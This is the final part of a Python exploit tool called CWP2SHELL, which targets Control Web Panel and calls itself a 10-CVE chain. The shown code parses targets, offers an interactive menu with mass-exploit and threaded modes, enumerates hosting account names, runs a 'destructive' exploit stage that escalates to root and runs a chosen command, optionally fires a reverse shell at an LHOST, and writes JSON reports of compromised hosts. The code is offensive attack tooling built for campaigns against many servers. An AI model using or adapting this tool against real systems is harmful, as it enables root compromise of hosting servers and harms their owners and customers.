            method = "POST / GET (module dispatch -> loopback API)"
        else:
            status = "VULNERABLE RCE (hosting user)"
            method = "POST (module cmd-injection)"
        extra = []
        if rootf:
            extra.append(("ROOT", rootf.evidence))
        if execf:
            extra.append(("LOCAL", execf.evidence))
        block = ui.exploited_block if not scan_mode else ui.vuln_block
        buf.append(str(
            block(
                url=target.url,
                status=status,
                method=method,
                shell=shell_url,
                uploader=uploader_url,
                extra=extra,
            )
        ))
    elif any(f.status == "VULN" for f in target.findings):
        buf.append(str(
            ui.vuln_block(
                url=target.url,
                status="VULNERABLE (chain entry reachable)",
                method="GET / POST (pre-auth module dispatch)",
                shell="",
                uploader="",
                extra=[("NOTE", "run --exploit to reach RCE")],
            )
        ))

    # --- one-line triage (machine readable) ---
    line = " ".join(f"{f.cve}={f.status}" for f in target.findings)
    verified = [f for f in target.findings if f.status == "VULN"]
    if root:
        buf.append(f"{ui.GREEN}# ROOT  {target.url}  {line}{ui.RESET}")
    elif verified:
        buf.append(f"{ui.GREEN}# VULN  {target.url}  {line}{ui.RESET}")
    elif target.unreachable:
        # A transport failure proves nothing about the target. Reporting CLEAN here
        # would be a fabricated verdict (verification-gate violation).
        buf.append(f"{ui.YELLOW}# UNREACHABLE {target.url}  {target.unreachable}{ui.RESET}")
    elif not target.findings:
        buf.append(f"{ui.YELLOW}# UNTESTED {target.url}  no probe completed{ui.RESET}")
    elif any(f.status == "UNTESTED" for f in target.findings) and not any(
            f.status in ("VULN", "SAFE") and f.stage != "fingerprint" for f in target.findings):
        # only fingerprint noise + skipped probes -> no verdict exists for this host
        buf.append(f"{ui.YELLOW}# UNTESTED {target.url}  not identified as CWP; no verdict{ui.RESET}")
    else:
        buf.append(f"# CLEAN {target.url}  {line}")
    return "\n".join(buf)

def _emit_buffered(target: Target, quiet: bool) -> None:
    """Print one target's whole report as a single write (no interleaving in mass mode)."""
    text = emit(target, quiet)
    if text:
        sys.stdout.write(text + "\n")
        sys.stdout.flush()




def load_json_report(target: Target, path: str) -> None:
    data = {
        "target": target.url,
        "host": target.host,
        "port": target.port,
        "account": target.account,
        "root": bool(target.__dict__.get("root_proof")),
        "root_proof": target.__dict__.get("root_proof"),
        "findings": [asdict(f) for f in target.findings],
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(path, "w") as fh:
        json.dump(data, fh, indent=2)
    print(f"[*] report: {path}")


# ---- cli -------------------------------------------------------------------------


def parse_target(raw: str) -> tuple[str, str, int]:
    """Accepts {ip}, {ip}:2083, https://{ip}:2083, host:port/path."""
    raw = raw.strip()
    scheme = "https"
    if "://" in raw:
        scheme, raw = raw.split("://", 1)
    raw = raw.split("/", 1)[0]
    if ":" in raw:
        host, port = raw.rsplit(":", 1)
        return host, scheme, int(port)
    return raw, scheme, ENDPOINTS["user_panel_2083"]



def _prompt(msg: str, default: str = "") -> str:
    try:
        v = input(f"{ui.PINK}{msg}{ui.RESET} ").strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)
    return v or default


def interactive_menu(args):
    """Numbered campaign menu: 1 single-scan, 2 single-exploit, 3 mass-scan, 4 mass-exploit."""
    print(ui.menu())
    choice = _prompt("Select [1-4] (0 to exit):")
    if choice in ("0", "q", "exit", ""):
        sys.exit(0)
    if choice not in ("1", "2", "3", "4"):
        print(f"{ui.RED}[!] invalid choice{ui.RESET}")
        sys.exit(2)

    mass = choice in ("3", "4")
    do_exploit = choice in ("2", "4")

    if mass:
        path = _prompt("Targets file [targets.txt]:", "targets.txt")
        if not os.path.exists(path):
            print(f"{ui.RED}[!] {path} not found{ui.RESET}")
            sys.exit(2)
        args.targets = path
        args.threads = int(_prompt("Threads [16]:", "16") or 16)
    else:
        args.url = [_prompt("Target (https://host:2083 or host:2083):")]
        if not args.url[0]:
            sys.exit(2)

    if not args.account:
        args.account = _prompt("Hosting account name (blank = oracle/wordlist):")
    if not args.account and not args.accounts_file:
        wl = _prompt("Account wordlist file (blank = built-in short list):")
        args.accounts_file = wl or None
        args.enumerate_accounts = True

    args.detect = not do_exploit
    args.exploit = do_exploit
    if do_exploit:
        print(f"{ui.YELLOW}[!] EXPLOIT mode is destructive (writes files, runs commands, escalates to root).{ui.RESET}")
        if _prompt("Type YES to continue:").upper() != "YES":
            sys.exit(0)
        args.i_know_what_im_doing = True
        rootcmd = _prompt("Root command to run (blank = id):")
        if rootcmd:
            args.command = rootcmd
        lh = _prompt("Reverse-shell LHOST (blank = skip):")
        if lh:
            args.lhost = lh
            args.revshell = True

    count = 0
    if mass and args.targets:
        try:
            count = sum(1 for ln in open(args.targets) if ln.strip() and not ln.startswith("#"))
        except Exception:
            count = 0
    mode = "exploit" if do_exploit else "scan"
    print()
    print(ui.campaign_header(mode, count, args.account or "auto/oracle"))
    print()
    return args


def main() -> int:
    ap = argparse.ArgumentParser(
        description="CWP2SHELL — Control Web Panel < 1.29 10-CVE chain (detect/exploit). "
        "Detect-only by default.",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "examples:\n"
            "  poc.py -u https://{ip}:2083 --detect\n"
            "  poc.py -u https://{ip}:2083 -a myacct --exploit --lhost 10.0.0.5 --lport 4444\n"
            "  poc.py --targets targets.txt --exploit -t 32 -o out.json\n"
        ),
    )
    ap.add_argument("-u", "--url", action="append", default=[], help="target URL/host:port (repeatable)")
    ap.add_argument("--targets", help="file with one target per line (scope = go-signal)")
    ap.add_argument("-a", "--account", help="known hosting account name (chain precondition)")
    ap.add_argument("--accounts-file", help="wordlist of candidate account names (oracle)")
    ap.add_argument("--detect", action="store_true", help="detect-only (default)")
    ap.add_argument("--exploit", action="store_true", help="enable destructive stages")
    ap.add_argument("--i-know-what-im-doing", action="store_true", help="allow the most invasive actions")
    ap.add_argument("-c", "--command", help="command to run as root (default: id)")
    ap.add_argument("--user", help="hosting account username (authenticated mode, builds >= 1.12)")
    ap.add_argument("--password", "--pass", dest="password", help="hosting account password")
    ap.add_argument("--revshell", action="store_true", help="fire a reverse shell at lhost:lport after root")
    ap.add_argument("--lhost", help="reverse-shell host (also enables --revshell path)")
    ap.add_argument("--lport", type=int, default=4444, help="reverse-shell port")
    ap.add_argument("--timeout", type=float, default=12.0)
    ap.add_argument("-t", "--threads", type=int, default=16)
    ap.add_argument("--proxy", help="proxy URL (mitmproxy friendly)")
    ap.add_argument("-o", "--json-out", help="write JSON report")
    ap.add_argument("-q", "--quiet", action="store_true")
    ap.add_argument("--enumerate-accounts", action="store_true", help="run the account oracle")
    ap.add_argument("--no-banner", action="store_true", help="suppress the pink banner")
    ap.add_argument("--menu", action="store_true", help="force the interactive menu")
    args = ap.parse_args()

    if not args.no_banner:
        print(ui.banner())

    # ---- interactive menu when called with no actionable arguments ----
    if args.menu or (len(sys.argv) == 1):
        args = interactive_menu(args)

    targets_raw = list(args.url)
    if args.targets:
        with open(args.targets) as fh:
            targets_raw += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    # convention: hyphen-targets.txt in cwd
    if not targets_raw and os.path.exists("targets.txt"):
        with open("targets.txt") as fh:
            targets_raw += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]

    if not targets_raw:
        ap.error("no target (-u/--targets/targets.txt)")

    h = Http(timeout=args.timeout, proxy=args.proxy)
    results = []

    def run_one(raw: str) -> Optional[Target]:
        host, scheme, port = parse_target(raw)
        t = Target(url=f"{scheme}://{host}:{port}", host=host, port=port, scheme=scheme,
                   account=args.account or "")
        t.__dict__["mode"] = "exploit" if (args.exploit and args.i_know_what_im_doing) else "scan"
        t.session = None
        log(f"\n[*] target {t.url}", args.quiet or args.threads > 1)
        try:
            if args.enumerate_accounts and not t.account:
                wl = None
                if args.accounts_file:
                    wl = [l.strip() for l in open(args.accounts_file) if l.strip()]
                cands = discover_account(t, h, args.quiet, wl)
                if cands:
                    t.account = cands[0]
                    if len(cands) > 1:
                        target_accounts = cands
                        log(f"[*] {len(cands)} account(s) present: {cands[:8]}", args.quiet)
                    # a 500 on the account path means the dispatcher may fatal before
                    # emitting output; probe the module path to classify it.
                    code = (t.__dict__.get("oracle_codes") or {}).get(t.account)
                    if code == 500:
                        log(f"[!] account '{t.account}' answers 500 (dispatcher fatal pre-auth) "
                            f"— probing module path", args.quiet)
            if not t.account:
                log("[-] no account name supplied (chain precondition); fingerprint only", args.quiet)
                fingerprint(t, h, args.quiet)
            # authenticated mode (builds >= 1.12 keep live sinks for a logged-in account)
            if args.user and args.password:
                if authenticate(t, h, args.user, args.password, args.quiet):
                    t.findings.append(
                        Finding("CVE-2026-73696", "authenticated session", "INFO",
                                f"logged in as {args.user}")
                    )
            elif args.exploit and args.i_know_what_im_doing:
                exploit(t, h, args.quiet)
                if t.__dict__.get("root_proof") and args.revshell and args.lhost:
                    run_reverse_shell(t, h, args.lhost, args.lport, args.quiet)
            else:
                detect(t, h, args.quiet)
        except KeyboardInterrupt:
            raise
        except Exception as e:
            log(f"[!] {t.url}: {e}", args.quiet)
        _emit_buffered(t, args.quiet)
        return t

    with concurrent.futures.ThreadPoolExecutor(max_workers=max(1, args.threads)) as ex:
        for t in ex.map(run_one, targets_raw):
            if t:
                results.append(t)

    if args.json_out:
        with open(args.json_out, "w") as fh:
            json.dump(
                [
                    {
                        "target": t.url,
                        "account": t.account,
                        "root": bool(t.__dict__.get("root_proof")),
                        "root_proof": t.__dict__.get("root_proof"),
                        "findings": [asdict(f) for f in t.findings],
                    }
                    for t in results
                ],
                fh,
                indent=2,
            )
        print(f"[*] wrote {args.json_out}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
